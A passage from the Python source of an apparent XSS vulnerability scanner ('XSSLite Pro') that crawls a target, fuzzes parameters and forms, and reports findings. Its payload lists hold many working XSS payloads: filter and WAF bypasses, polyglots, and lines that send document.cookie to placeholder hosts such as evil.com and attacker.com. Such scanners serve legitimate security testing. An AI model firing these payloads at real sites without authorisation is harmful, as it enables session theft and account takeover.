            {'payload': "MARKER<marquee onstart=alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<meter onmouseover=alert(1)>0</meter>", 'detection': 'marker'},
            {'payload': "MARKER<time datetime=\"alert(1)\" onmouseover=alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<object type=\"text/x-scriptlet\" data=\"http://jsfiddle.net/pdf/\">", 'detection': 'marker'},
            
            # ===== Encoding/Unicode Bypass =====
            {'payload': "MARKER<scr\x00ipt>alert(1)</scr\x00ipt>", 'detection': 'marker'},
            {'payload': "MARKER<sc\x00ript>alert(1)</sc\x00ript>", 'detection': 'marker'},
            {'payload': "MARKER<scr\u0000ipt>alert(1)</scr\u0000ipt>", 'detection': 'marker'},
            {'payload': "MARKER<svg><script>eval('ale'+'rt(1)')</script></svg>", 'detection': 'marker'},
            
            # ===== DOM-based payloads (High Security) =====
            {'payload': "MARKER<img src=x onerror=\"window.location='http://evil.com/?c='+document.cookie\">", 'detection': 'marker'},
            {'payload': "MARKER<svg/onload=\"eval(atob('YWxlcnQoMSk='))\">", 'detection': 'marker'},  # base64 encoded alert(1)
            
            # ===== Double Encoding Bypass =====
            {'payload': "MARKER%3Cscript%3Ealert(1)%3C/script%3E", 'detection': 'marker'},
            {'payload': "MARKER%253Cscript%253Ealert(1)%253C/script%253E", 'detection': 'marker'},
            
            # ===== Mix Case Bypass =====
            {'payload': "MARKER<ScRiPt>alert(1)</sCrIpT>", 'detection': 'marker'},
            {'payload': "MARKER<iMg sRc=x oNeRrOr=alert(1)>", 'detection': 'marker'},
            
            # ===== Filter Evasion =====
            {'payload': "MARKER<img src=x onerror=alert(1) onerror=alert(1)>", 'detection': 'marker'},
            {'payload': "MARKER<svg/onload=alert(1) xmlns/onload=alert(1)>", 'detection': 'marker'},
        ]
    
    def get_default_payloads(self):
        """Get comprehensive default payloads"""
        return [
            # Basic payloads
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "<svg onload=alert('XSS')>",
            "<body onload=alert('XSS')>",
            "<iframe src=javascript:alert('XSS')>",
            
            # Event handlers
            "' onmouseover=alert('XSS') '",
            "\" onfocus=alert('XSS') autofocus \"",
            "autofocus onfocus=alert('XSS')",
            "onclick=alert('XSS')",
            
            # JavaScript URIs
            "javascript:alert('XSS')",
            "JaVaScRiPt:alert('XSS')",
            "javascript:alert(document.domain)",
            
            # Data URI
            "data:text/html,<script>alert('XSS')</script>",
            "data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4=",
            
            # SVG payloads
            "<svg><script>alert('XSS')</script></svg>",
            "<svg><animate onbegin=alert('XSS') attributeName=x dur=1s>",
            
            # Polyglot payloads
            "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert('XSS') )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert('XSS')//>\\x3e",
            
            # WAF bypass payloads
            "<script>alert`XSS`</script>",
            "<script>alert(String.fromCharCode(88,83,83))</script>",
            "<img src=x oneonerrorrror=alert('XSS')>",
            "<scr<script>ipt>alert('XSS')</scr</script>ipt>",
            
            # Blind XSS payloads
            "<script>fetch('http://attacker.com/?c='+document.cookie)</script>",
            "<img src='http://attacker.com/?c='+document.cookie>",
            
            # DOM-based
            "'-alert('XSS')-'",
            "\\'-alert('XSS')//",
            "{{constructor.constructor('alert(\"XSS\")')()}}",
            
            # Template injection
            "${alert('XSS')}",
            "#{alert('XSS')}",
            "{{alert('XSS')}}",
            
            # HTML5 payloads
            "<details open ontoggle=alert('XSS')>",
            "<video><source onerror=alert('XSS')>",
            "<audio src=x onerror=alert('XSS')>",
            
            # CSS-based
            "<style>@import 'javascript:alert(\"XSS\")';</style>",
            "<div style=background-image:url(javascript:alert('XSS'))>",
            
            # Encoded payloads
            "%3Cscript%3Ealert%28%27XSS%27%29%3C%2Fscript%3E",
            "&lt;script&gt;alert('XSS')&lt;/script&gt;",
            
            # Null byte injection
            "<script>alert('XSS')%00</script>",
            
            # UTF-7
            "+ADw-script+AD4-alert('XSS')+ADw-/script+AD4-",
            
            # CRLF injection
            "%0D%0A%0D%0A<script>alert('XSS')</script>",
            
            # Unicode bypass
            "<script>alert('XSS')</script>",
            "＜script＞alert('XSS')＜/script＞",
            
            # Mutation events
            "<img src=x onloadend=alert('XSS')>",
            "<input autofocus onblur=alert('XSS')>",
        ]

    # ===== MAIN SCAN FUNCTION =====
    def scan(self, url, wordlist=None, crawl=True, fuzz=True, test_forms=True, max_pages=30):
        """Main scanning function"""
        start_time = time.time()
        
        # Load payloads
        payloads = self.load_payloads(wordlist)
        
        # Phase 1: Crawling
        discovered = None
        if crawl:
            discovered = self.crawl_website(url, max_pages=max_pages)
        else:
            # Even without crawling, fetch the target URL to extract forms
            discovered = {
                'urls': {url},
                'forms': [],
                'parameters': defaultdict(set),
                'endpoints': set(),
                'stored_xss_candidates': []
            }
            
            # Fetch the target page to extract forms
            try:
                self.print_info(f"Fetching target URL: {url}")
                response = self.session.get(url, timeout=10, verify=False)
                soup = bs(response.text, "html.parser")
                
                # Debug: print page title
                title = soup.find('title')
                if title:
                    self.print_info(f"Page title: {title.text}")
                
                # Debug: count all form elements
                all_forms = soup.find_all("form")
                self.print_info(f"Found {len(all_forms)} <form> tags")
                
                # Also check for input elements that might be in a form
                all_inputs = soup.find_all(["input", "textarea", "button"])
                self.print_info(f"Found {len(all_inputs)} input/textarea/button elements")
                
                # Extract forms from the target page
                for form in all_forms:
                    form_data = self.extract_form_details(form, url)
                    discovered['forms'].append(form_data)
                    
                    # Check if this form is a stored XSS candidate
                    if self.is_stored_xss_form(form_data, soup):
                        discovered['stored_xss_candidates'].append(form_data)
                        self.print_info(f"Found stored XSS candidate form: {form_data['action']}")
                
                self.print_info(f"Extracted {len(discovered['forms'])} forms from target URL")
            except Exception as e:
                self.print_warning(f"Could not fetch target URL for form extraction: {e}")
        
        all_results = []
        
        # Phase 2: Test discovered URLs
        print(f"\n{Colors.BOLD}[PHASE 2] TESTING DISCOVERED RESOURCES{Colors.RESET}")
        
        # Test each URL
        for test_url in list(discovered['urls'])[:20]:  # Limit to 20 URLs for speed
            self.print_status(f"Testing URL: {test_url}")
            
            # Fuzz parameters
            if fuzz and "?" in test_url:
                fuzz_results = self.fuzz_parameters(test_url, payloads)
                all_results.extend(fuzz_results)
            
            # Quick reflection test
            try:
                test_string = f"XSSLiteTest{random.randint(1000, 9999)}"
                test_url_with_param = f"{test_url}{'&' if '?' in test_url else '?'}test={test_string}"
                test_response = self.session.get(test_url_with_param, timeout=5, verify=False)
                
                if test_string in test_response.text:
                    self.print_vuln(f"Reflection found in {test_url}")
            except:
                pass
        
        # Phase 3: Test forms (including stored XSS)
        print(f"\n{Colors.BOLD}[PHASE 3] TESTING FORMS{Colors.RESET}")
        print(f"[*] Found {len(discovered['forms'])} forms to test")
        print(f"[*] Found {len(discovered.get('stored_xss_candidates', []))} stored XSS candidates")
        
        if test_forms and discovered['forms']:
            form_results = self.test_forms(
                discovered['forms'], 
                payloads, 
                discovered_urls=discovered['urls'],
                stored_candidates=discovered.get('stored_xss_candidates', [])
            )
            all_results.extend(form_results)
        
        # Phase 4: Test endpoints
        print(f"\n{Colors.BOLD}[PHASE 4] TESTING API ENDPOINTS{Colors.RESET}")
        for endpoint in list(discovered['endpoints'])[:10]:  # Limit endpoints
            self.print_status(f"Testing endpoint: {endpoint}")
            # Add endpoint testing logic here
        
        # Generate report
        elapsed = time.time() - start_time
        self.generate_report(all_results, elapsed, discovered)
        
        return all_results
    
    def generate_report(self, results, elapsed_time, discovered):
        """Generate comprehensive report"""
        print(f"\n{Colors.CYAN}{'='*80}{Colors.RESET}")
        print(f"{Colors.BOLD}{Colors.CYAN}SCAN REPORT{Colors.RESET}")
        print(f"{Colors.CYAN}{'='*80}{Colors.RESET}")
        
        # Statistics
        print(f"\n{Colors.BOLD}Statistics:{Colors.RESET}")
        print(f"  Scan Duration: {elapsed_time:.1f} seconds")
        print(f"  URLs Discovered: {len(discovered['urls'])}")
        print(f"  Forms Found: {len(discovered['forms'])}")
        print(f"  Stored XSS Candidates: {len(discovered.get('stored_xss_candidates', []))}")
        print(f"  Endpoints Found: {len(discovered['endpoints'])}")
        print(f"  Parameters Found: {sum(len(params) for params in discovered['parameters'].values())}")
        
        # Vulnerabilities
        print(f"\n{Colors.BOLD}Vulnerabilities Found: {len(results)}{Colors.RESET}")
        
        if results:
            # Group by type
            vuln_types = defaultdict(list)
            for result in results:
                if isinstance(result, dict):
                    vuln_types[result.get('type', 'Unknown')].append(result)
                else:
                    vuln_types['Unknown'].append(result)
            
            for vuln_type, vulns in vuln_types.items():
                print(f"\n  {Colors.RED}{vuln_type}: {len(vulns)}{Colors.RESET}")
                for i, vuln in enumerate(vulns[:5]):  # Show first 5 of each type
                    if isinstance(vuln, dict):
                        if 'form_url' in vuln:
                            print(f"    {i+1}. Form: {vuln.get('form_url', 'N/A')}")
                            print(f"       Field: {vuln.get('field', 'N/A')}")
                            print(f"       Payload: {vuln.get('payload', 'N/A')[:80]}")
                            if 'verification_url' in vuln:
                                print(f"       Stored at: {vuln.get('verification_url', 'N/A')}")
                        else:
                            print(f"    {i+1}. {vuln.get('parameter', 'N/A')} - {vuln.get('payload', 'N/A')[:50]}...")
                    else:
                        print(f"    {i+1}. {vuln}")
                if len(vulns) > 5:
                    print(f"    ... and {len(vulns) - 5} more")
        
        # Recommendations
        print(f"\n{Colors.BOLD}Recommendations:{Colors.RESET}")
        if results:
            print(f"  {Colors.RED}✗ Immediate action required{Colors.RESET}")
            print("  - Implement proper input validation")
            print("  - Use Content Security Policy (CSP)")
            print("  - Enable XSS protection headers")
            print("  - Sanitize all user inputs")
            print("  - Use output encoding for stored content")
        else:
            print(f"  {Colors.GREEN}✓ Good security posture detected{Colors.RESET}")
            print("  - Continue regular security testing")
            print("  - Consider implementing additional security headers")
        
        print(f"\n{Colors.YELLOW}[*] Scan completed at {time.strftime('%Y-%m-%d %H:%M:%S')}{Colors.RESET}")

# ===== MAIN FUNCTION =====
def main():
    parser = argparse.ArgumentParser(description="XSSLite Pro - Advanced XSS Scanner with Stored XSS Detection")
    parser.add_argument("-u", "--url", required=True, help="Target URL")
    parser.add_argument("-w", "--wordlist", help="Payloads wordlist file")
    parser.add_argument("-v", "--verbose", action="store_true", help="Verbose output")
    parser.add_argument("--no-crawl", action="store_true", help="Disable crawling")
    parser.add_argument("--no-fuzz", action="store_true", help="Disable fuzzing")
    parser.add_argument("--no-forms", action="store_true", help="Disable form testing")
    parser.add_argument("--threads", type=int, default=5, help="Number of threads (default: 5)")
    parser.add_argument("--max-pages", type=int, default=30, help="Maximum pages to crawl (default: 30)")
    
    # Authentication options
    parser.add_argument("--cookies", help="Cookies for authentication (e.g., 'PHPSESSID=abc123; security=low')")
    parser.add_argument("--auth-url", help="URL for authentication")
    parser.add_argument("--auth-data", help="Authentication data (e.g., 'username=admin&password=password')")
    
    args = parser.parse_args()
    
    print_banner()
    
    # Create scanner instance with authentication
    scanner = XSSScanner(
        verbose=args.verbose, 
        threads=args.threads,
        cookies=args.cookies,
        auth_url=args.auth_url,
        auth_data=args.auth_data
    )
    
    try:
        results = scanner.scan(
            args.url,
            wordlist=args.wordlist,
            crawl=not args.no_crawl,
            fuzz=not args.no_fuzz,
            test_forms=not args.no_forms,
            max_pages=args.max_pages
        )
        
        # Save results to file
        if results:
            timestamp = time.strftime("%Y%m%d_%H%M%S")
            filename = f"xss_scan_{timestamp}.json"
            with open(filename, 'w') as f:
                json.dump(results, f, indent=2)
            print(f"\n{Colors.GREEN}[+] Results saved to {filename}{Colors.RESET}")
        
    except KeyboardInterrupt:
        print(f"\n{Colors.RED}[!] Scan interrupted by user{Colors.RESET}")
        sys.exit(0)
    except Exception as e:
        print(f"{Colors.RED}[!] Fatal error: {e}{Colors.RESET}")
        sys.exit(1)

if __name__ == "__main__":
    main()
